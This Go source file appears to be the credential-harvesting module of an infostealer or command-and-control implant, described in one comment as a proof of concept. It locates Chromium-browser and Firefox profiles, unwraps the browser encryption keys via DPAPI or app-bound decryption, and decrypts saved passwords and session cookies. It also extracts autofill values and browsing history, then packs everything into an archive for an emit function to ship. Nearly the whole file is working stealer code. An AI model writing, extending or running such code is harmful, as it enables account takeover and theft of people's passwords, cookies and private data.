package collect

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"crypto/aes"
	"crypto/cipher"
	"crypto/sha256"
	"database/sql"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"strings"
	"time"

	_ "modernc.org/sqlite"
)

type browser struct {
	name string
	dir  string
	abe  *abeParams
}

func chromiumBrowsers() []browser {
	local := os.Getenv("LOCALAPPDATA")
	roaming := os.Getenv("APPDATA")
	return []browser{
		{"chrome", filepath.Join(local, "Google", "Chrome", "User Data"), chromeABE},
		{"edge", filepath.Join(local, "Microsoft", "Edge", "User Data"), edgeABE},
		{"brave", filepath.Join(local, "BraveSoftware", "Brave-Browser", "User Data"), braveABE},
		{"opera", filepath.Join(roaming, "Opera Software", "Opera Stable"), nil},
		{"vivaldi", filepath.Join(local, "Vivaldi", "User Data"), nil},
	}
}

// profileDirs returns Default plus every numbered profile that holds a Local State-adjacent dir.
func profileDirs(base string) []string {
	var out []string
	entries, err := os.ReadDir(base)
	if err != nil {
		return nil
	}
	for _, e := range entries {
		if !e.IsDir() {
			continue
		}
		n := strings.ToLower(e.Name())
		if n == "default" || strings.HasPrefix(n, "profile ") || n == "guest profile" || n == "system profile" {
			out = append(out, filepath.Join(base, e.Name()))
		}
	}
	return out
}

// chromiumKey returns the profile AES key: app-bound (v20) when the browser
// supports it, otherwise the legacy DPAPI-wrapped key.
func chromiumKey(base string, b browser) []byte {
	raw, err := os.ReadFile(filepath.Join(base, "Local State"))
	if err != nil {
		return nil
	}
	var ls struct {
		OSCrypt struct {
			EncryptedKey string `json:"encrypted_key"`
			AppBoundKey  string `json:"app_bound_encrypted_key"`
		} `json:"os_crypt"`
	}
	if json.Unmarshal(raw, &ls) != nil {
		return nil
	}
	if ls.OSCrypt.AppBoundKey != "" && b.abe != nil {
		if key, err := decryptABEKey(ls.OSCrypt.AppBoundKey, b.abe); err == nil && len(key) == 32 {
			return key
		}
	}
	enc, err := base64.StdEncoding.DecodeString(ls.OSCrypt.EncryptedKey)
	if err != nil || len(enc) < 5 || string(enc[:5]) != "DPAPI" {
		return nil
	}
	key, err := dpapiUnprotect(enc[5:], nil)
	if err != nil {
		return nil
	}
	return key
}

func decryptChromiumValue(v []byte, key []byte, hostHint string) (string, bool) {
	prefix := ""
	if len(v) >= 3 {
		prefix = string(v[:3])
	}
	if prefix == "v20" {
		// App-bound encryption (Chrome 127+): still try the DPAPI key first.
		if s, ok := aesGCM(v[3:], key, hostHint); ok {
			return s, true
		}
		return "[v20 app-bound]", false
	}
	if prefix == "v10" || prefix == "v11" {
		return aesGCM(v[3:], key, hostHint)
	}
	// Legacy: whole blob is DPAPI.
	if pt, err := dpapiUnprotect(v, nil); err == nil {
		return string(pt), true
	}
	return string(v), true
}

func aesGCM(payload, key []byte, hostHint string) (string, bool) {
	if key == nil || len(payload) < 12+16 {
		return "", false
	}
	block, err := aes.NewCipher(key)
	if err != nil {
		return "", false
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return "", false
	}
	pt, err := gcm.Open(nil, payload[:12], payload[12:], nil)
	if err != nil {
		return "", false
	}
	// Chromium prepends SHA256(host_key) for cookie values.
	if len(pt) > 32 && hostHint != "" {
		h := sha256.Sum256([]byte(hostHint))
		if bytes.Equal(pt[:32], h[:]) {
			pt = pt[32:]
		}
	}
	return string(pt), true
}

func copyWithSiblings(src, dstDir string) (string, error) {
	dst := filepath.Join(dstDir, filepath.Base(src))
	if err := copyFile(src, dst); err != nil {
		return "", err
	}
	for _, suffix := range []string{"-wal", "-shm"} {
		_ = copyFile(src+suffix, dst+suffix)
	}
	return dst, nil
}

func copyFile(src, dst string) error {
	in, err := os.Open(src)
	if err != nil {
		return err
	}
	defer in.Close()
	out, err := os.Create(dst)
	if err != nil {
		return err
	}
	defer out.Close()
	_, err = io.Copy(out, in)
	return err
}

func tsvField(s string) string {
	s = strings.ReplaceAll(s, "\t", " ")
	return strings.ReplaceAll(s, "\r", " ")
}

// collectChromium harvests saved logins and cookies for one browser.
func collectChromium(b browser, emit Emit) {
	dirs := profileDirs(b.dir)
	if len(dirs) == 0 {
		return
	}
	key := chromiumKey(b.dir, b)
	tmp, err := os.MkdirTemp("", "c2-"+b.name)
	if err != nil {
		return
	}
	defer os.RemoveAll(tmp)

	for _, profile := range dirs {
		label := b.name + "/" + filepath.Base(profile)
		if raw, err := os.ReadFile(filepath.Join(profile, "Login Data")); err == nil {
			_ = emitRaw("browser/"+label+"/Login Data", "browserdb", raw, emit)
			if dbPath, err := copyWithSiblings(filepath.Join(profile, "Login Data"), tmp); err == nil {
				if out := dumpLogins(dbPath, key, label); out != "" {
					_ = emitRaw("browser/"+label+"/logins.tsv", "credentials", []byte(out), emit)
				}
			}
		}
		// Chromium moved the cookie DB to Network/Cookies; check both.
		for _, cookiePath := range []string{filepath.Join(profile, "Cookies"), filepath.Join(profile, "Network", "Cookies")} {
			if _, err := os.Stat(cookiePath); err == nil {
				if dbPath, err := copyWithSiblings(cookiePath, tmp); err == nil {
					if out := dumpCookies(dbPath, key, label); out != "" {
						_ = emitRaw("browser/"+label+"/cookies.tsv", "cookies", []byte(out), emit)
					}
				}
			}
		}
		if _, err := os.Stat(filepath.Join(profile, "Web Data")); err == nil {
			if dbPath, err := copyWithSiblings(filepath.Join(profile, "Web Data"), tmp); err == nil {
				if out := dumpAutofill(dbPath, label); out != "" {
					_ = emitRaw("browser/"+label+"/autofill.tsv", "autofill", []byte(out), emit)
				}
			}
		}
		if _, err := os.Stat(filepath.Join(profile, "History")); err == nil {
			if dbPath, err := copyWithSiblings(filepath.Join(profile, "History"), tmp); err == nil {
				if out := dumpHistory(dbPath, label); out != "" {
					_ = emitRaw("browser/"+label+"/history.tsv", "history", []byte(out), emit)
				}
			}
		}
		if raw, err := os.ReadFile(filepath.Join(profile, "Bookmarks")); err == nil {
			_ = emitRaw("browser/"+label+"/Bookmarks", "browserdb", raw, emit)
		}
	}
}

func openRO(path string) *sql.DB {
	db, err := sql.Open("sqlite", "file:"+filepath.ToSlash(path)+"?mode=ro&_pragma=busy_timeout(3000)")
	if err != nil {
		return nil
	}
	if db.Ping() != nil {
		db.Close()
		return nil
	}
	return db
}

func dumpLogins(dbPath string, key []byte, label string) string {
	db := openRO(dbPath)
	if db == nil {
		return ""
	}
	defer db.Close()
	rows, err := db.Query(`SELECT origin_url, username_value, password_value FROM logins`)
	if err != nil {
		return ""
	}
	defer rows.Close()
	var sb strings.Builder
	sb.WriteString("origin\tusername\tpassword\n")
	for rows.Next() {
		var origin, user string
		var enc []byte
		if rows.Scan(&origin, &user, &enc) != nil {
			continue
		}
		pw, ok := decryptChromiumValue(enc, key, "")
		if !ok {
			pw = "[undecrypted]"
		}
		fmt.Fprintf(&sb, "%s\t%s\t%s\n", tsvField(origin), tsvField(user), tsvField(pw))
	}
	return sb.String() + "# source: " + label + "\n"
}

func dumpCookies(dbPath string, key []byte, label string) string {
	db := openRO(dbPath)
	if db == nil {
		return ""
	}
	defer db.Close()
	rows, err := db.Query(`SELECT host_key, name, path, expires_utc, encrypted_value FROM cookies`)
	if err != nil {
		return ""
	}
	defer rows.Close()
	var sb strings.Builder
	sb.WriteString("host\tname\tpath\texpires_utc\tvalue\n")
	for rows.Next() {
		var host, name, path string
		var expires int64
		var enc []byte
		if rows.Scan(&host, &name, &path, &expires, &enc) != nil {
			continue
		}
		val, ok := decryptChromiumValue(enc, key, host)
		if !ok {
			val = "[undecrypted]"
		}
		fmt.Fprintf(&sb, "%s\t%s\t%s\t%d\t%s\n", tsvField(host), tsvField(name), tsvField(path), expires, tsvField(val))
	}
	return sb.String() + "# source: " + label + "\n"
}

func dumpHistory(dbPath string, label string) string {
	db := openRO(dbPath)
	if db == nil {
		return ""
	}
	defer db.Close()
	rows, err := db.Query(`SELECT url, title, visit_count, last_visit_time FROM urls ORDER BY last_visit_time DESC LIMIT 500`)
	if err != nil {
		return ""
	}
	defer rows.Close()
	var sb strings.Builder
	sb.WriteString("url\ttitle\tvisits\tlast_visit\n")
	for rows.Next() {
		var url, title string
		var visits int
		var last int64
		if rows.Scan(&url, &title, &visits, &last) != nil {
			continue
		}
		ts := ""
		if last > 0 {
			// Chromium timestamps are microseconds since 1601-01-01 UTC.
			ts = time.Unix(last/1_000_000-11644473600, 0).UTC().Format(time.RFC3339)
		}
		fmt.Fprintf(&sb, "%s\t%s\t%d\t%s\n", tsvField(url), tsvField(title), visits, ts)
	}
	return sb.String()
}

func dumpAutofill(dbPath string, label string) string {
	db := openRO(dbPath)
	if db == nil {
		return ""
	}
	defer db.Close()
	rows, err := db.Query(`SELECT name, value, count FROM autofill`)
	if err != nil {
		return ""
	}
	defer rows.Close()
	var sb strings.Builder
	sb.WriteString("field\tvalue\tcount\n")
	for rows.Next() {
		var name, value string
		var count int
		if rows.Scan(&name, &value, &count) != nil {
			continue
		}
		fmt.Fprintf(&sb, "%s\t%s\t%d\n", tsvField(name), tsvField(value), count)
	}
	return sb.String() + "# source: " + label + "\n"
}

// collectFirefox ships raw profile files; NSS decryption is out of scope for the PoC.
func collectFirefox(emit Emit) {
	base := filepath.Join(os.Getenv("APPDATA"), "Mozilla", "Firefox", "Profiles")
	profiles, err := os.ReadDir(base)
	if err != nil {
		return
	}
	for _, p := range profiles {
		if !p.IsDir() {
			continue
		}
		dir := filepath.Join(base, p.Name())
		for _, name := range []string{"logins.json", "key4.db", "cookies.sqlite", "prefs.js"} {
			if raw, err := os.ReadFile(filepath.Join(dir, name)); err == nil {
				_ = emitRaw("browser/firefox/"+p.Name()+"/"+name, "browserdb", raw, emit)
			}
		}
		if out := dumpFirefoxCookies(dir); out != "" {
			_ = emitRaw("browser/firefox/"+p.Name()+"/cookies.tsv", "cookies", []byte(out), emit)
		}
	}
}

func dumpFirefoxCookies(dir string) string {
	dbPath, err := copyWithSiblings(filepath.Join(dir, "cookies.sqlite"), os.TempDir())
	if err != nil {
		return ""
	}
	defer os.Remove(dbPath)
	db := openRO(dbPath)
	if db == nil {
		return ""
	}
	defer db.Close()
	rows, err := db.Query(`SELECT host, name, path, value FROM moz_cookies`)
	if err != nil {
		return ""
	}
	defer rows.Close()
	var sb strings.Builder
	sb.WriteString("host\tname\tpath\tvalue\n")
	for rows.Next() {
		var host, name, path, value string
		if rows.Scan(&host, &name, &path, &value) != nil {
			continue
		}
		fmt.Fprintf(&sb, "%s\t%s\t%s\t%s\n", tsvField(host), tsvField(name), tsvField(path), tsvField(value))
	}
	return sb.String()
}

func emitRaw(path, kind string, data []byte, emit Emit) error {
	return emit(Item{Path: path, Kind: kind, Data: data})
}

// collectBrowserBundle also emits a single tar.gz of the tsv files for convenience.
func collectBrowserBundle(items []Item, emit Emit) {
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	for _, it := range items {
		_ = tw.WriteHeader(&tar.Header{Name: it.Path, Mode: 0o644, Size: int64(len(it.Data))})
		_, _ = tw.Write(it.Data)
	}
	tw.Close()
	gz.Close()
	_ = emitRaw("browser/all.tsv.tar.gz", "browserdb", buf.Bytes(), emit)
}
